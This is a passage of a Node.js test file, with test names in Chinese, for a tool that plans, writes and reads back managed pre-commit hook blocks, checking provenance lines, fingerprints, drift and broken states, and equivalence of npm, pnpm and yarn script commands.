        lint: { state: 'missing', command: '', provenance: 'missing:preset:declined' },
        type: { state: 'missing', command: '', provenance: 'missing:preset:declined' },
        test: { state: 'missing', command: '', provenance: 'missing:preset:declined' }
      }
    }
  ];
  for (const badPreset of badPresets) {
    const wsBad = makeSetupWorkspace(t, { setup: { preset: badPreset } });
    plan(wsBad, scan(wsBad).file, { expect: EXIT.ERROR });
  }

  // 4. 修改任一门禁命令应同步改变所有纪律产物的 __INPUT__
  const wsCmd1 = makeSetupWorkspace(t);
  const wsCmd2 = makeSetupWorkspace(t, { scripts: { test: 'node --test', lint: 'eslint .' } });
  const planCmd1 = plan(wsCmd1, scan(wsCmd1).file).plan;
  const planCmd2 = plan(wsCmd2, scan(wsCmd2).file).plan;
  for (const block of ['pre-commit-hook', 'coding-standards', 'release-discipline', 'agent-roles', 'resident-discipline']) {
    const in1 = planCmd1.actions.find((a) => a.block === block).replacements.__INPUT__;
    const in2 = planCmd2.actions.find((a) => a.block === block).replacements.__INPUT__;
    assert.notEqual(in1, in2, `命令变更必须传播到 ${block} 的 __INPUT__`);
  }
});

test('独立无标记文档保持 PAUSE；错配标记不视为 managed；支持 layer0/resident 两阶段写入与 --baseline 复用', (t) => {
  const ws = makeSetupWorkspace(t, { setup: { stage: 'layer0' } });
  fs.writeFileSync(path.join(ws.repo, 'CODING_STANDARDS.md'), '# 手写编码规范\n', 'utf8');
  fs.mkdirSync(path.join(ws.repo, 'docs'), { recursive: true });
  // 故意写错配块名的伪标记到 ARTIFACTS.md
  fs.writeFileSync(
    path.join(ws.repo, 'docs', 'ARTIFACTS.md'),
    '<!-- lazypack:start block=wrong-name src=DECISIONS.md@0.7.0 gen=0123456789abcdef input=0123456789abcdef fp=e3b0c44298fc1c14 -->\n<!-- lazypack:end block=artifacts-register -->\n',
    'utf8'
  );

  // 准备调用方写前基线（仅包含本阶段可能写入的目标）
  const managedScript = path.join(ws.skill, 'scripts', 'managed_blocks.mjs');
  const filesJson = path.join(ws.out, 'layer0-files.json');
  const baseline = path.join(ws.out, 'layer0-baseline.json');
  fs.writeFileSync(filesJson, JSON.stringify(['.githooks/pre-commit', 'CODING_STANDARDS.md', 'RELEASE.md', 'docs/agents/roles.md']), 'utf8');
  assert.equal(spawnSync(process.execPath, [managedScript, 'snapshot', '--cwd', ws.repo, '--files-json', filesJson, '--out', baseline], { cwd: ws.repo, encoding: 'utf8' }).status, 0);

  const { file: facts1 } = scan(ws);
  const { file: plan1File, plan: plan1 } = plan(ws, facts1);
  assert.ok(plan1.paused.some((item) => item.path === 'CODING_STANDARDS.md' && item.state === 'paused'));
  assert.equal(plan1.actions.some((a) => a.path === 'CODING_STANDARDS.md'), false, '无标记独立文件应 PAUSE 跳过写入');
  assert.equal(plan1.actions.some((a) => a.block === 'resident-discipline'), false, 'layer0 阶段不写常驻入口');

  helper(ws, ['execute', '--cwd', ws.repo, '--plan', plan1File, '--approved-fp', plan1.planFp, '--baseline', baseline], { expect: EXIT.OK });
  assert.equal(fs.readFileSync(path.join(ws.repo, 'CODING_STANDARDS.md'), 'utf8'), '# 手写编码规范\n');
  assert.equal(spawnSync(process.execPath, [managedScript, 'verify', '--cwd', ws.repo, '--baseline', baseline], { cwd: ws.repo, encoding: 'utf8' }).status, 0);

  // 第 2 阶段：先直接 resident 阶段测试错配 ARTIFACTS.md 被判 broken（省略其指针），再补合法 ARTIFACTS.md 重跑 resident 纳入指针
  const answers = readJson(ws.answers);
  answers.answers.setup.stage = 'resident';
  fs.writeFileSync(ws.answers, JSON.stringify(answers), 'utf8');
  const { file: planBrokenResFile, plan: planBrokenRes } = plan(ws, scan(ws).file);
  helper(ws, ['execute', '--cwd', ws.repo, '--plan', planBrokenResFile, '--approved-fp', planBrokenRes.planFp], { expect: EXIT.OK });
  const residentBeforeArt = fs.readFileSync(path.join(ws.repo, 'AGENTS.md'), 'utf8');
  assert.doesNotMatch(residentBeforeArt, /\*\*编码标准\*\*/, 'paused 的 CODING_STANDARDS.md 不应写入指针');
  assert.doesNotMatch(residentBeforeArt, /\*\*产物登记册\*\*/, '标记错配的 ARTIFACTS.md 应判 broken 而不写入指针');
  assert.match(residentBeforeArt, /\*\*发版纪律\*\*/);
  assert.match(residentBeforeArt, /\*\*角色与职责\*\*/);

  // 写入合法受管 ARTIFACTS.md 后，resident 阶段重新采样并补入产物登记册指针
  fs.rmSync(path.join(ws.repo, 'docs', 'ARTIFACTS.md'));
  writeValidArtifactsRegister(ws);
  const { file: planResFile, plan: planRes } = plan(ws, scan(ws).file);
  helper(ws, ['execute', '--cwd', ws.repo, '--plan', planResFile, '--approved-fp', planRes.planFp], { expect: EXIT.OK });
  const residentAfterArt = fs.readFileSync(path.join(ws.repo, 'AGENTS.md'), 'utf8');
  assert.match(residentAfterArt, /\*\*产物登记册\*\*/, '§5.6 写入合法登记册后，resident 阶段应自动补入登记册指针');
});

// readback（#128）
// ---------------------------------------------------------------------------

test('readback：有效出处行与 fp 一致 → valid，四个槽逐字恢复', (t) => {
  const workspace = makeBareWorkspace(t);
  const commandWithQuote = "npx prettier --write 'src/**/*.ts'";
  const text = renderHook(workspace, {
    slotStatuses: { format: 'missing', lint: 'wired', type: 'wired', test: 'install-failed' },
    slotCommands: { format: commandWithQuote, lint: 'npm run lint', type: 'npm test', test: 'node --test' },
    provenances: {
      format: 'missing:preset:declined',
      lint: 'wired:preset:recommended',
      type: 'wired:preset:recommended',
      test: 'install-failed:preset:install-error'
    }
  });
  writeHook(workspace, text);

  const { facts, result } = readback(workspace);
  assert.match(result.stdout, /读回完成：\.githooks\/pre-commit 状态 valid（4 个槽，machineFp [0-9a-f]{64}）/);
  assert.equal(facts.schema, 'lazypack-facts/1');
  assert.equal(facts.scope, 'full');
  assert.deepEqual(facts.covers, [7]);
  assert.deepEqual(facts.judgments, []);
  assert.equal(facts.machineFp, independentDigest(facts.facts));
  assert.deepEqual(
    facts.facts.map((fact) => fact.id),
    [
      HOOK_STATE_FACT_ID,
      `${HOOK_STATE_FACT_ID}#format`,
      `${HOOK_STATE_FACT_ID}#lint`,
      `${HOOK_STATE_FACT_ID}#test`,
      `${HOOK_STATE_FACT_ID}#type`
    ]
  );

  const state = stateFactOf(facts);
  assert.equal(state.item, 7);
  assert.equal(state.source, 'machine');
  assert.equal(state.value.path, HOOK_REL);
  assert.equal(state.value.state, 'valid');
  assert.deepEqual(state.value.preset, { id: 'ts-biome-vitest', version: '0.1.0' });
  assert.deepEqual(state.value.block, { name: 'pre-commit-hook', style: 'sh' });
  assert.equal(state.value.header.gen, 'fedcba9876543210');
  assert.equal(state.value.header.fp, hookFingerprint(text));
  assert.equal(state.value.currentFp, hookFingerprint(text));
  assert.equal(state.value.diff, null);
  assert.deepEqual(state.evidence, { path: HOOK_REL, locator: 'lazypack:start block=pre-commit-hook' });

  assert.equal(slotFactsOf(facts).length, 4);
  assert.deepEqual(slotFactOf(facts, 'format').value, {
    slot: 'format',
    state: 'missing',
    source: 'preset',
    reason: 'declined',
    status: 'missing',
    command: commandWithQuote
  });
  assert.deepEqual(slotFactOf(facts, 'lint').value, {
    slot: 'lint',
    state: 'wired',
    source: 'preset',
    reason: 'recommended',
    status: 'wired',
    command: 'npm run lint'
  });
  assert.deepEqual(slotFactOf(facts, 'type').value, {
    slot: 'type',
    state: 'wired',
    source: 'preset',
    reason: 'recommended',
    status: 'wired',
    command: 'npm test'
  });
  assert.deepEqual(slotFactOf(facts, 'test').value, {
    slot: 'test',
    state: 'install-failed',
    source: 'preset',
    reason: 'install-error',
    status: 'install-failed',
    command: 'node --test'
  });
  assert.deepEqual(slotFactOf(facts, 'format').evidence, { path: HOOK_REL, locator: 'FORMAT_STATUS/FORMAT_CMD' });
});

test('readback：TS+Python 双配方出处按 id 排序恢复，槽出处完整且不重复命令', (t) => {
  const workspace = makeBareWorkspace(t);
  fs.rmSync(workspace.repo, { recursive: true, force: true });
  fs.cpSync(MIXED_FIXTURE, workspace.repo, { recursive: true });
  const lines = [
    'lazypack:preset id=python-uv-ruff version=0.1.0 format=wired:preset:recommended lint=wired:preset:recommended test=wired:preset:recommended type=wired:preset:recommended',
    'lazypack:preset id=ts-biome-vitest version=0.1.0 format=wired:preset:recommended lint=wired:preset:recommended test=wired:preset:recommended type=wired:preset:recommended'
  ].join('\n# ');
  writeHook(workspace, renderHook(workspace, { provenanceLine: lines }));
  const facts = readback(workspace).facts;
  const state = stateFactOf(facts);
  assert.equal(state.value.state, 'valid');
  assert.equal(state.value.preset, null);
  assert.deepEqual(state.value.presets, [
    { id: 'python-uv-ruff', version: '0.1.0' },
    { id: 'ts-biome-vitest', version: '0.1.0' }
  ]);
  for (const slot of SLOT_NAMES) {
    assert.deepEqual(slotFactOf(facts, slot).value.provenances, [
      'wired:preset:recommended',
      'wired:preset:recommended'
    ]);
    assert.deepEqual(slotFactOf(facts, slot).value.provenanceRecords, [
      { kind: 'recipe', id: 'python-uv-ruff', version: '0.1.0', provenance: 'wired:preset:recommended' },
      { kind: 'recipe', id: 'ts-biome-vitest', version: '0.1.0', provenance: 'wired:preset:recommended' }
    ]);
  }
  assert.equal(slotFactOf(facts, 'lint').value.command, 'npm run lint');
});

test('readback：多配方加 existing 行按行种类恢复，且 plan 保留全部 provenance', (t) => {
  const workspace = makeWorkspace(t);
  const lines = [
    'lazypack:preset id=python-uv-ruff version=0.1.0 format=wired:preset:recommended lint=install-failed:preset:install-error test=wired:preset:recommended type=wired:preset:recommended',
    'lazypack:preset id=ts-biome-vitest version=0.1.0 format=wired:preset:recommended lint=wired:preset:recommended test=wired:preset:recommended type=wired:preset:recommended',
    'lazypack:preset existing format=wired:existing:pre-existing lint=wired:existing:pre-existing test=wired:existing:pre-existing type=wired:existing:pre-existing'
  ].join('\n# ');
  writeHook(workspace, renderHook(workspace, { provenanceLine: lines }));
  const rb = readback(workspace);
  const state = stateFactOf(rb.facts);
  assert.equal(state.value.state, 'valid');
  assert.deepEqual(state.value.presets, [
    { id: 'python-uv-ruff', version: '0.1.0' },
    { id: 'ts-biome-vitest', version: '0.1.0' }
  ]);
  assert.equal(slotFactOf(rb.facts, 'lint').value.status, 'wired');
  assert.deepEqual(slotFactOf(rb.facts, 'lint').value.provenanceRecords, [
    { kind: 'recipe', id: 'python-uv-ruff', version: '0.1.0', provenance: 'install-failed:preset:install-error' },
    { kind: 'recipe', id: 'ts-biome-vitest', version: '0.1.0', provenance: 'wired:preset:recommended' },
    { kind: 'existing', id: null, version: null, provenance: 'wired:existing:pre-existing' }
  ]);

  const { file, facts } = scan(workspace);
  const result = plan(workspace, file, { readbackFile: rb.file }).plan;
  for (const slot of SLOT_NAMES) {
    const planned = slotOf(result, slot);
    assert.deepEqual(planned.hook.provenances, slotFactOf(rb.facts, slot).value.provenanceRecords);
    assert.deepEqual(planned.outcomes.wired.provenances, slotFactOf(rb.facts, slot).value.provenanceRecords);
  }
  assert.deepEqual(result.hooks[0].presets, state.value.presets);
});

test('readback：existing-only 与单配方加 existing 均拒绝，不恢复部分历史', (t) => {
  const workspace = makeBareWorkspace(t);
  for (const provenanceLine of [
    'lazypack:preset existing format=wired:existing:pre-existing lint=wired:existing:pre-existing test=wired:existing:pre-existing type=wired:existing:pre-existing',
    'lazypack:preset id=ts-biome-vitest version=0.1.0 format=wired:preset:recommended lint=wired:preset:recommended test=wired:preset:recommended type=wired:preset:recommended\n# lazypack:preset existing format=wired:existing:pre-existing lint=wired:existing:pre-existing test=wired:existing:pre-existing type=wired:existing:pre-existing'
  ]) {
    writeHook(workspace, renderHook(workspace, { provenanceLine }));
    const facts = readback(workspace).facts;
    assert.equal(stateFactOf(facts).value.state, 'broken');
    assert.equal(stateFactOf(facts).value.diff.kind, 'provenance-shape');
    assert.equal(slotFactsOf(facts).length, 0);
  }
});

test('plan --readback：canonical input.presets 数量不一致时全有或全无拒绝', (t) => {
  const workspace = makeWorkspace(t);
  const text = renderHook(workspace);
  writeHook(workspace, text);
  const { file } = scan(workspace);
  const rb = readback(workspace);
  const answers = readJson(workspace.answers);
  answers.answers.presets = [
    { id: 'python-uv-ruff', version: '0.1.0' },
    { id: 'ts-biome-vitest', version: '0.1.0' }
  ];
  fs.writeFileSync(workspace.answers, `${JSON.stringify(answers, null, 2)}\n`, 'utf8');
  const { result, plan: produced } = plan(workspace, file, { readbackFile: rb.file, expect: EXIT.ERROR });
  assert.equal(produced, null);
  assert.match(result.stderr, /canonical input\.presets 不一致/);
});

test('回答文件的 answers.presets 必须按 id 字典序排列', (t) => {
  const workspace = makeWorkspace(t);
  const { file } = scan(workspace);
  const answers = readJson(workspace.answers);
  answers.answers.presets = [
    { id: 'ts-biome-vitest', version: '0.1.0' },
    { id: 'python-uv-ruff', version: '0.1.0' }
  ];
  fs.writeFileSync(workspace.answers, `${JSON.stringify(answers, null, 2)}\n`, 'utf8');
  const { result, plan: produced } = plan(workspace, file, { expect: EXIT.ERROR });
  assert.equal(produced, null);
  assert.match(result.stderr, /answers\.presets 必须按 id 的字典序排列/);
});

test('plan --readback：无出处正文也不得绕过 canonical input.presets 数量校验', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(workspace, renderHook(workspace, { includeProvenance: false }));
  const { file } = scan(workspace);
  const rb = readback(workspace);
  const answers = readJson(workspace.answers);
  answers.answers.presets = [
    { id: 'python-uv-ruff', version: '0.1.0' },
    { id: 'ts-biome-vitest', version: '0.1.0' }
  ];
  fs.writeFileSync(workspace.answers, `${JSON.stringify(answers, null, 2)}\n`, 'utf8');
  const { result, plan: produced } = plan(workspace, file, { readbackFile: rb.file, expect: EXIT.ERROR });
  assert.equal(produced, null);
  assert.match(result.stderr, /canonical input\.presets 不一致/);
});

test('readback：未变更的旧单配方事实不新增 presets 字段，且 plan 保持兼容', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(workspace, renderHook(workspace));
  const { file } = scan(workspace);
  const rb = readback(workspace);
  const current = readJson(rb.file);
  const currentState = current.facts.find((fact) => fact.kind === 'hook-managed-block');
  assert.ok(currentState);
  assert.equal(Object.hasOwn(currentState.value, 'presets'), false);
  const legacy = current;
  for (const fact of legacy.facts) {
    if (fact.value && Object.prototype.hasOwnProperty.call(fact.value, 'presets')) delete fact.value.presets;
  }
  legacy.machineFp = independentDigest(legacy.facts);
  fs.writeFileSync(rb.file, `${JSON.stringify(legacy, null, 2)}\n`, 'utf8');
  const { plan: produced } = plan(workspace, file, { readbackFile: rb.file });
  assert.ok(produced);
  assert.equal(produced.readbackFp, legacy.machineFp);
});

test('readback：手改正文但 header fp 未更新 → drift，零槽事实、无 preset', (t) => {
  const workspace = makeBareWorkspace(t);
  const text = renderHook(workspace);
  const edited = text.replace("FORMAT_CMD='npm run format'", "FORMAT_CMD='npm run format --check'");
  assert.notEqual(edited, text);
  writeHook(workspace, edited);

  const facts = readback(workspace).facts;
  const state = stateFactOf(facts);
  assert.equal(state.value.state, 'drift');
  assert.equal(state.value.diff.kind, 'fp-mismatch');
  assert.equal(state.value.header.fp, hookFingerprint(text));
  assert.notEqual(state.value.currentFp, state.value.header.fp);
  assert.equal(state.value.preset, null);
  assert.equal(slotFactsOf(facts).length, 0);
});

test('readback：删 end 标记或注释风格混用 → broken，零恢复值', (t) => {
  const workspace = makeBareWorkspace(t);
  writeHook(workspace, renderHook(workspace).replace(/# lazypack:end block=pre-commit-hook\n/, ''));
  const boundary = readback(workspace).facts;
  const boundaryState = stateFactOf(boundary);
  assert.equal(boundaryState.value.state, 'broken');
  assert.equal(boundaryState.value.diff.kind, 'boundary');
  assert.equal(boundaryState.value.header, null);
  assert.equal(boundaryState.value.currentFp, null);
  assert.equal(boundaryState.value.block, null);
  assert.equal(boundaryState.value.preset, null);
  assert.equal(slotFactsOf(boundary).length, 0);

  const mixed = renderHook(workspace).replace('# lazypack:end block=pre-commit-hook', '<!-- lazypack:end block=pre-commit-hook -->');
  writeHook(workspace, mixed);
  const mixedFacts = readback(workspace).facts;
  const mixedState = stateFactOf(mixedFacts);
  assert.equal(mixedState.value.state, 'broken');
  assert.equal(mixedState.value.diff.kind, 'header');
  assert.equal(mixedState.value.preset, null);
  assert.equal(slotFactsOf(mixedFacts).length, 0);
});

test('readback：有托管块但无出处行 → no-provenance，四个槽按 existing/pre-existing 恢复', (t) => {
  const workspace = makeBareWorkspace(t);
  const text = renderHook(workspace, {
    includeProvenance: false,
    slotStatuses: { format: 'n/a', lint: 'wired', type: 'missing', test: 'install-failed' },
    slotCommands: { format: 'biome format --write', lint: 'npm run lint', type: 'npm test', test: 'node --test' }
  });
  writeHook(workspace, text);

  const facts = readback(workspace).facts;
  const state = stateFactOf(facts);
  assert.equal(state.value.state, 'no-provenance');
  assert.equal(state.value.preset, null);
  assert.equal(state.value.diff, null);
  assert.equal(slotFactsOf(facts).length, 4);
  for (const slot of SLOT_NAMES) {
    const fact = slotFactOf(facts, slot);
    assert.equal(fact.value.source, 'existing');
    assert.equal(fact.value.reason, 'pre-existing');
    assert.equal(fact.value.state, fact.value.status);
  }
  assert.equal(slotFactOf(facts, 'format').value.command, 'biome format --write');
  assert.equal(slotFactOf(facts, 'format').value.status, 'n/a');
  assert.equal(slotFactOf(facts, 'test').value.command, 'node --test');
  assert.equal(slotFactOf(facts, 'test').value.status, 'install-failed');
});

test('readback：没有 Hook → absent，facts 只有一条状态事实', (t) => {
  const workspace = makeBareWorkspace(t);
  const facts = readback(workspace).facts;
  assert.equal(facts.facts.length, 1);
  const state = stateFactOf(facts);
  assert.equal(state.value.state, 'absent');
  assert.equal(state.value.header, null);
  assert.equal(state.value.currentFp, null);
  assert.equal(state.value.block, null);
  assert.equal(state.value.preset, null);
  assert.equal(state.value.diff, null);
  assert.deepEqual(state.evidence, { path: HOOK_REL, locator: 'none' });
  assert.equal(slotFactsOf(facts).length, 0);

  // .githooks 存在但 Hook 文件缺失：仍是 absent，locator 不冒充「有文件」。
  fs.mkdirSync(path.join(workspace.repo, '.githooks'));
  const dirOnly = stateFactOf(readback(workspace).facts);
  assert.equal(dirOnly.value.state, 'absent');
  assert.deepEqual(dirOnly.evidence, { path: HOOK_REL, locator: 'none' });
});

test('readback：Hook 存在但没有托管块 → unmanaged，零恢复值', (t) => {
  const workspace = makeBareWorkspace(t);
  fs.mkdirSync(path.join(workspace.repo, '.githooks'), { recursive: true });
  fs.writeFileSync(hookFile(workspace), '#!/bin/sh\nnpm test\n', 'utf8');

  const facts = readback(workspace).facts;
  assert.equal(facts.facts.length, 1);
  const state = stateFactOf(facts);
  assert.equal(state.value.state, 'unmanaged');
  assert.equal(state.value.header, null);
  assert.equal(state.value.currentFp, null);
  assert.equal(state.value.block, null);
  assert.equal(state.value.preset, null);
  assert.equal(state.value.diff, null);
  assert.deepEqual(state.evidence, { path: HOOK_REL, locator: 'file' });
  assert.equal(slotFactsOf(facts).length, 0);
});

test('readback：CRLF 检出加 BOM 与 LF 夹具恢复值逐字相同，且不改写 Hook 字节', (t) => {
  const text = renderHook(makeBareWorkspace(t), {
    slotStatuses: { format: 'missing', lint: 'wired', type: 'wired', test: 'wired' }
  });
  const lfWorkspace = makeBareWorkspace(t);
  writeHook(lfWorkspace, text);
  const lfFacts = readback(lfWorkspace).facts;

  const crlfWorkspace = makeBareWorkspace(t);
  writeHook(crlfWorkspace, text, { crlf: true, bom: true });
  const before = fs.readFileSync(hookFile(crlfWorkspace));
  const crlfFacts = readback(crlfWorkspace).facts;
  assert.deepEqual(crlfFacts.facts, lfFacts.facts);
  assert.equal(crlfFacts.machineFp, lfFacts.machineFp);
  assert.deepEqual(fs.readFileSync(hookFile(crlfWorkspace)), before);
});

test('readback：同一份 Hook 连读两次，输出逐字节相同', (t) => {
  const workspace = makeBareWorkspace(t);
  writeHook(workspace, renderHook(workspace));
  const first = readback(workspace, { out: path.join(workspace.out, 'one.json') });
  const second = readback(workspace, { out: path.join(workspace.out, 'two.json') });
  assert.deepEqual(second.facts, first.facts);
  assert.equal(fs.readFileSync(second.file, 'utf8'), fs.readFileSync(first.file, 'utf8'));
});

test('readback：出处行语法非法 → broken，diff provenance-grammar，零恢复值', (t) => {
  const workspace = makeBareWorkspace(t);
  const text = renderHook(workspace, {
    provenanceLine:
      'lazypack:preset id=ts-biome-vitest version=0.1.0 format=wiredx:preset:recommended lint=wired:preset:recommended test=wired:preset:recommended type=wired:preset:recommended'
  });
  writeHook(workspace, text);

  const facts = readback(workspace).facts;
  const state = stateFactOf(facts);
  assert.equal(state.value.state, 'broken');
  assert.equal(state.value.diff.kind, 'provenance-grammar');
  assert.equal(state.value.diff.line, 3);
  assert.equal(state.value.header, null);
  assert.equal(state.value.preset, null);
  assert.equal(slotFactsOf(facts).length, 0);
});

test('plan --readback：Hook 命令覆盖扫描命令，from 指向 hook 槽事实，preset 不被改写成 existing', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(workspace, renderHook(workspace));
  const { file, facts } = scan(workspace);
  const rb = readback(workspace);
  const { plan: result } = plan(workspace, file, { readbackFile: rb.file });

  assert.equal(result.readbackFp, rb.facts.machineFp);
  assert.deepEqual(result.hooks, [
    { from: HOOK_STATE_FACT_ID, path: HOOK_REL, state: 'valid', preset: { id: 'ts-biome-vitest', version: '0.1.0' } }
  ]);
  for (const slot of SLOT_NAMES) {
    const planned = slotOf(result, slot);
    assert.equal(planned.commandSource, 'hook');
    assert.equal(planned.from, `${HOOK_STATE_FACT_ID}#${slot}`);
    assert.equal(planned.command, DEFAULT_SLOT_COMMANDS[slot]);
    assert.equal(planned.cwd, '.');
    assert.equal(planned.origin, 'existing');
    assert.deepEqual(planned.needs, []);
    assert.deepEqual(planned.hook, { state: 'wired', provenance: 'wired:preset:recommended', status: 'wired' });
    assert.deepEqual(planned.outcomes, {
      wired: { provenance: 'wired:preset:recommended', writeCommand: true }
    });
  }
  assert.equal(slotOf(result, 'format').hook.provenance.split(':')[1], 'preset');
  assert.equal(result.factsFp, facts.machineFp);
  const { planFp, ...rest } = result;
  assert.equal(planFp, independentDigest(rest));
});

test('plan --readback：Hook 记录命令 A 而扫描是命令 B → 退出 1，stderr 同时出现 A 与 B', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(workspace, renderHook(workspace, { slotCommands: { format: 'npm run format:check' } }));
  const { file } = scan(workspace);
  const rb = readback(workspace);

  const { result, plan: produced } = plan(workspace, file, { readbackFile: rb.file, expect: EXIT.ERROR });
  assert.equal(produced, null);
  assert.match(result.stderr, /槽 format：Hook 记录命令「npm run format:check」≠ 本轮扫描命令「npm run format」/);
});

test('plan --readback：readback 后 Hook 变了 → 退出 4 并指出变化', (t) => {
  const workspace = makeWorkspace(t);
  const text = renderHook(workspace);
  writeHook(workspace, text);
  const { file } = scan(workspace);
  const rb = readback(workspace);

  const changed = withFingerprint(text.replace("FORMAT_CMD='npm run format'", "FORMAT_CMD='npm run format --write'"));
  writeHook(workspace, changed);

  const { result, plan: produced } = plan(workspace, file, { readbackFile: rb.file, expect: EXIT.STALE });
  assert.equal(produced, null);
  assert.match(result.stderr, /machineFp 不一致/);
  assert.match(result.stderr, /变化：hook:\.githooks\/pre-commit/);
});

test('readback：槽命令含换行 → 按单引号边界扫描，逐字恢复', (t) => {
  const workspace = makeBareWorkspace(t);
  const multiline = 'node --test\n  --experimental-strip-types';
  writeHook(workspace, renderHook(workspace, { slotCommands: { test: multiline } }));

  const facts = readback(workspace).facts;
  assert.equal(stateFactOf(facts).value.state, 'valid');
  assert.equal(slotFactOf(facts, 'test').value.command, multiline);
});

test('readback：正文命令里出现 lazypack:preset 字样，不被当作出处行', (t) => {
  const workspace = makeBareWorkspace(t);
  let text = renderHook(workspace);
  text = text.replace(/^(# lazypack:preset .*)$/m, '$1\necho lazypack:preset-is-not-a-provenance-line');
  writeHook(workspace, withFingerprint(text));

  const facts = readback(workspace).facts;
  const state = stateFactOf(facts);
  assert.equal(state.value.state, 'valid');
  assert.deepEqual(state.value.preset, { id: 'ts-biome-vitest', version: '0.1.0' });
  assert.equal(slotFactsOf(facts).length, 4);
});

test('readback：出处行状态与 <SLOT>_STATUS 不一致 → broken，零恢复值', (t) => {
  const workspace = makeBareWorkspace(t);
  writeHook(
    workspace,
    renderHook(workspace, {
      slotStatuses: { format: 'missing' },
      provenances: { format: 'wired:preset:recommended' }
    })
  );

  const facts = readback(workspace).facts;
  const state = stateFactOf(facts);
  assert.equal(state.value.state, 'broken');
  assert.equal(state.value.diff.kind, 'slot-state-mismatch');
  assert.equal(typeof state.value.diff.line, 'number');
  assert.equal(state.value.header, null);
  assert.equal(state.value.preset, null);
  assert.equal(slotFactsOf(facts).length, 0);
});

test('plan --readback：Hook 漂移或损坏 → 退出 1，不猜出处也不按扫描继续', (t) => {
  const workspace = makeWorkspace(t);
  const text = renderHook(workspace);
  writeHook(workspace, text.replace("FORMAT_CMD='npm run format'", "FORMAT_CMD='npm run format --check'"));
  const { file } = scan(workspace);

  const drifted = readback(workspace);
  const first = plan(workspace, file, { readbackFile: drifted.file, expect: EXIT.ERROR });
  assert.equal(first.plan, null);
  assert.match(first.result.stderr, /受管 Hook 当前状态为 drift/);

  writeHook(workspace, text.replace(/# lazypack:end block=pre-commit-hook\n/, ''));
  const broken = readback(workspace);
  const second = plan(workspace, file, { readbackFile: broken.file, expect: EXIT.ERROR });
  assert.equal(second.plan, null);
  assert.match(second.result.stderr, /受管 Hook 当前状态为 broken/);
  assert.match(second.result.stderr, /第 \d+ 行/);
});

test('plan --readback：unmanaged 的 Hook 在 readback 后变了 → 退出 4（靠 contentFp）', (t) => {
  const workspace = makeWorkspace(t);
  fs.mkdirSync(path.join(workspace.repo, '.githooks'), { recursive: true });
  fs.writeFileSync(hookFile(workspace), '#!/bin/sh\nnpm test\n', 'utf8');
  const { file } = scan(workspace);
  const rb = readback(workspace);
  assert.equal(stateFactOf(rb.facts).value.state, 'unmanaged');

  fs.appendFileSync(hookFile(workspace), '# edited after readback\n');
  const { result, plan: produced } = plan(workspace, file, { readbackFile: rb.file, expect: EXIT.STALE });
  assert.equal(produced, null);
  assert.match(result.stderr, /变化：hook:\.githooks\/pre-commit/);
});

test('plan --readback：只改托管块之外的字节 → 读回不变，计划照常', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(workspace, renderHook(workspace));
  const { file } = scan(workspace);
  const rb = readback(workspace);

  fs.appendFileSync(hookFile(workspace), '\n# trailing note outside the managed block\n');
  const { plan: produced } = plan(workspace, file, { readbackFile: rb.file });
  assert.ok(produced);
  assert.equal(produced.readbackFp, rb.facts.machineFp);
});

test('plan --readback：多个槽同时不一致 → 一次列出全部，不择一', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(
    workspace,
    renderHook(workspace, { slotCommands: { format: 'npm run format:check', lint: 'npm run lint:ci' } })
  );
  const { file } = scan(workspace);
  const rb = readback(workspace);

  const { result, plan: produced } = plan(workspace, file, { readbackFile: rb.file, expect: EXIT.ERROR });
  assert.equal(produced, null);
  assert.match(result.stderr, /槽 format：Hook 记录命令「npm run format:check」/);
  assert.match(result.stderr, /槽 lint：Hook 记录命令「npm run lint:ci」/);
});

test('plan --readback：Hook 记录未接线而扫描找到命令 → 退出 1，不把推荐命令当既有命令', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(
    workspace,
    renderHook(workspace, {
      slotStatuses: { format: 'missing' },
      provenances: { format: 'missing:preset:declined' }
    })
  );
  const { file } = scan(workspace);
  const rb = readback(workspace);

  const { result, plan: produced } = plan(workspace, file, { readbackFile: rb.file, expect: EXIT.ERROR });
  assert.equal(produced, null);
  assert.match(result.stderr, /槽 format：Hook 记录为未接线（Hook 里记的是「npm run format」，状态 missing）/);
});

test('plan --readback：Hook 记录未接线且扫描也没有 → 该槽不出命令，仍标来自 Hook', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(
    workspace,
    renderHook(workspace, {
      slotStatuses: { format: 'missing' },
      provenances: { format: 'missing:preset:declined' }
    })
  );
  editPackageJson(workspace, (manifest) => {
    delete manifest.scripts.format;
    return manifest;
  });
  const { file } = scan(workspace);
  const rb = readback(workspace);

  const { plan: produced } = plan(workspace, file, { readbackFile: rb.file });
  const planned = slotOf(produced, 'format');
  assert.equal(planned.origin, 'none');
  assert.equal(planned.command, null);
  assert.equal(planned.cwd, null);
  assert.equal(planned.commandSource, 'hook');
  assert.deepEqual(planned.hook, { state: 'missing', provenance: 'missing:preset:declined', status: 'missing' });
  assert.deepEqual(planned.outcomes, { missing: { provenance: 'missing:preset:declined', writeCommand: false } });
});

test('sameScriptInvocation：npm 生命周期白名单，pnpm/yarn 一律可省略 run', async (t) => {
  const workspace = makeBareWorkspace(t);
  const { sameScriptInvocation } = await import(
    pathToFileURL(path.join(workspace.skill, 'scripts', 'setup_helper.mjs')).href
  );
  const same = [
    ['pnpm test', 'pnpm run test'],
    ['pnpm lint', 'pnpm run lint'],
    ['yarn lint', 'yarn run lint'],
    ['npm test', 'npm run test'],
    ['npm start', 'npm run start']
  ];
  const different = [
    ['npm lint', 'npm run lint'],
    ['npm version', 'npm run version'],
    ['pnpm lint', 'yarn run lint'],
    ['pnpm lint', 'pnpm run lint:ci']
  ];
  for (const [left, right] of same) {
    assert.equal(sameScriptInvocation(left, right), true, `${left} vs ${right} 应视为同一调用`);
  }
  for (const [left, right] of different) {
    assert.equal(sameScriptInvocation(left, right), false, `${left} vs ${right} 不应视为同一调用`);
  }
});

test('plan --readback：pnpm run test 与 pnpm test 视为同一调用，仍逐字保留 Hook 命令', (t) => {
  const workspace = makeWorkspace(t);
  editPackageJson(workspace, (manifest) => {
    manifest.packageManager = 'pnpm@9.0.0';
    return manifest;
  });
  writeHook(
    workspace,
    renderHook(workspace, {
      slotCommands: {
        format: 'pnpm run format',
        lint: 'pnpm run lint',
        type: 'pnpm run test',
        test: 'pnpm run test'
      }
    })
  );
